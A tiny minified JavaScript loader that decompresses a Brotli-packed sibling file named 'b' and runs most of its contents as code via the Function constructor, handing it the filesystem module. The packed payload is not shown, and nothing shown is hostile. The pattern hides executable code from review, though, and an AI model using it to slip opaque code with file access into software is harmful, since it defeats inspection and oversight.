import*as F from'fs';import*as Z from'zlib';let d=Z.brotliDecompressSync(F.readFileSync(import.meta.dirname+'/b')),n=d.readUInt16LE(0);Function('F','W',d.subarray(2+n)+'')(F,d.subarray(2,2+n))
